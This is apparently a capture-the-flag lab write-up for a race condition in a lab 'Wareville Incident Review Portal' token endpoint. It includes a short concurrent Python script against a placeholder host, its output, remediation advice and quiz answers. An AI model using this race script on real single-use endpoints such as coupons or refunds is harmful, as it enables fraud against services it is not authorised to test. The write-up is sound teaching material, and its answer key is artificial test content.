
# 🎄 Advent of Cyber 2026: Day 12, Last Cookie Standing

**Wareville Incident Review Portal:** How firing ten concurrent HTTP requests broke a one-token-per-report rule via a race condition.

**Topics:** Race Conditions · TOCTOU (Time-of-Check to Time-of-Use) · Concurrency · HTTP POST · Atomic Operations · Idempotency

---

## 📖 Overview

As alerts stack up inside the SOC Hall, McSkidy discovers that the **GET Bandits** are working through Wareville's web applications endpoint by endpoint.

One anomaly stands out in the **Wareville Incident Review Portal**: a single high-risk report has generated multiple valid investigation tokens.

Instead of bypassing the AI incident reviewer or breaking authentication, the attackers exploited a timing flaw in the backend's token-generation logic—a **race condition**.

### Learning Objectives

- Explain how race conditions occur when concurrent requests access and modify the same backend state.
- Identify the sensitive HTTP request responsible for issuing an investigation token.
- Use a Python script with concurrent threads to test an endpoint and confirm vulnerable behaviour.
- Understand how to enforce single-use rules safely on the backend.

---

## 🧰 Setup

| Component | Purpose |
| :--- | :--- |
| **Target VM (Start Lab Machine)** | Wareville Incident Review Portal at `http://MACHINE_IP/` |
| **AttackBox** | Browser-based attacking machine running Python `requests` |

> ⚠️ **Only test systems you own or are explicitly authorised to test, such as this lab.**

---

## 🍪 Task: Racing the Backend

### What Is a Race Condition?

Imagine a single cookie left in the SOC Hall. Two elves check if it is still available at the exact same moment—before the first claim is recorded, both checks return `yes`, and both elves claim the same cookie.

The Wareville Incident Review Portal follows a vulnerable three-step sequence:

1. Check whether the report already has an investigation token.
2. Generate the investigation token.
3. Mark the report as processed.

Because there is a timing window between **checking** and **updating**, multiple concurrent requests can all pass step 1 before any of them reaches step 3.

The AI classifier only recommends an action—it does not enforce security controls.

---

### Step 1: Test Sequential Behaviour

Clicking **Issue Investigation Token** once on **Report #12** generates a single token and flips the status from `Token issued: No` to `Token issued: Yes`.

Clicking it a second time fails with an error because the report is already marked as processed.

Sequential requests look safe.

### Step 2: Identify the Sensitive Request

Clicking the button sends the following request to the backend:

```http
POST /api/reports/12/issue-token
```

| Part | Meaning |
| :--- | :--- |
| `POST` | HTTP method indicating a state-changing action |
| `/api/reports/12/issue-token` | Token-generation endpoint for Report `#12` |

### Step 3: Reset & Send Concurrent Requests

After clicking **Reset Lab** to clear the existing token, running a multi-threaded Python script (`exploit.py`) sends 10 `POST` requests simultaneously using `ThreadPoolExecutor`.

**Python Script:**

```python
import concurrent.futures
import requests

URL = "http://MACHINE_IP/api/reports/12/issue-token"

def issue_token():
    response = requests.post(URL)
    return response.json()

with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
    results = list(executor.map(lambda _: issue_token(), range(10)))

for result in results:
    print(result)
```

### Step 4: Observe the Output

Running the script *before* resetting the lab returns errors as expected:

**Plaintext:**

```text
{'message': 'Token already issued for this report.', 'status': 'error'}
```

Running it *after* resetting the lab triggers the race condition—all 10 concurrent threads pass the check and receive valid, unique investigation tokens.

**Plaintext:**

```text
{'ai_risk': 'High', 'message': 'Investigation token issued.', 'status': 'success', 'token': 'INV-12-N4I6AR'}
{'ai_risk': 'High', 'message': 'Investigation token issued.', 'status': 'success', 'token': 'INV-12-LAZBXI'}
{'ai_risk': 'High', 'message': 'Investigation token issued.', 'status': 'success', 'token': 'INV-12-QOP88D'}
{'ai_risk': 'High', 'message': 'Investigation token issued.', 'status': 'success', 'token': 'INV-12-3GQ05N'}
{'ai_risk': 'High', 'message': 'Investigation token issued.', 'status': 'success', 'token': 'INV-12-GNU6PU'}
{'ai_risk': 'High', 'message': 'Investigation token issued.', 'status': 'success', 'token': 'INV-12-029B9P'}
{'ai_risk': 'High', 'message': 'Investigation token issued.', 'status': 'success', 'token': 'INV-12-IL7V5G'}
{'ai_risk': 'High', 'message': 'Investigation token issued.', 'status': 'success', 'token': 'INV-12-RSKTY1'}
{'ai_risk': 'High', 'message': 'Investigation token issued.', 'status': 'success', 'token': 'INV-12-XAP7X7'}
{'ai_risk': 'High', 'message': 'Investigation token issued.', 'status': 'success', 'token': 'INV-12-5S85G1'}
```

Refreshing the portal confirms multiple tokens in the **Token History** table and reveals the flag.

---

## 🛡️ Remediation: How to Fix It

Security rules must hold up under concurrency, not just sequential clicks.

| Mitigation | How It Works |
| :--- | :--- |
| **Atomic operations** | Combine validation and state update into a single indivisible operation so no other request can slip between them. |
| **Database locking** | Lock the report record while checking/issuing a token to serialise concurrent requests. |
| **Transactions & uniqueness constraints** | Enforce a `UNIQUE` constraint on `report_id` at the database level so duplicate tokens physically cannot be inserted. |
| **Idempotency controls** | Ensure repeated requests for the same logical operation return the existing result instead of minting new tokens. |

---

## ✅ Answers

> ⚠️ **Spoilers**

| Question | Answer |
| :--- | :--- |
| What type of vulnerability can happen when multiple requests interact with the same resource at nearly the same time? | `Race Condition` |
| What makes a race condition possible when several requests reach the same resource before the backend updates its state? | `Concurrency` |
| How many investigation tokens should one report generate? | `1` |
| What HTTP method is used to issue the token? | `POST` |
| Is the AI classifier the root cause of this vulnerability (yea/nay)? | `nay` |
| What flag is revealed after you generate multiple investigation tokens for the same report? | `THM{REDACTED}` |

---

## 🧠 Key Takeaways

### Attacker View

**1. Look for single-use actions**

Coupons, refunds, invites, votes, and one-time tokens are prime race condition targets.

**2. Test sequentially, then concurrently**

Just because a UI button disables or rejects a second click doesn't mean the backend handles parallel requests safely.

**3. Keep tooling simple**

A short `ThreadPoolExecutor` script in Python (or Burp Suite's single-packet attack) is enough to confirm timing flaws.

### Defender View

**1. Never trust application-level check-then-act**

Without locks or atomic updates, concurrent requests will bypass validation.

**2. Enforce invariants in the database**

`UNIQUE` constraints and proper transaction isolation guarantee the one-token-per-report rule even if application code races.

**3. Separate advisory AI from enforcement**

AI classifiers recommend actions; backend controls must enforce them.

---

## 🎯 Final Takeaway

A race condition occurs when multiple requests access and modify shared resources simultaneously, allowing operations that should happen only once to execute multiple times.

**The fundamental lesson: Never rely on sequential application logic for concurrency safety. Enforce critical business rules through atomic operations, database transactions, locking, and uniqueness constraints.**
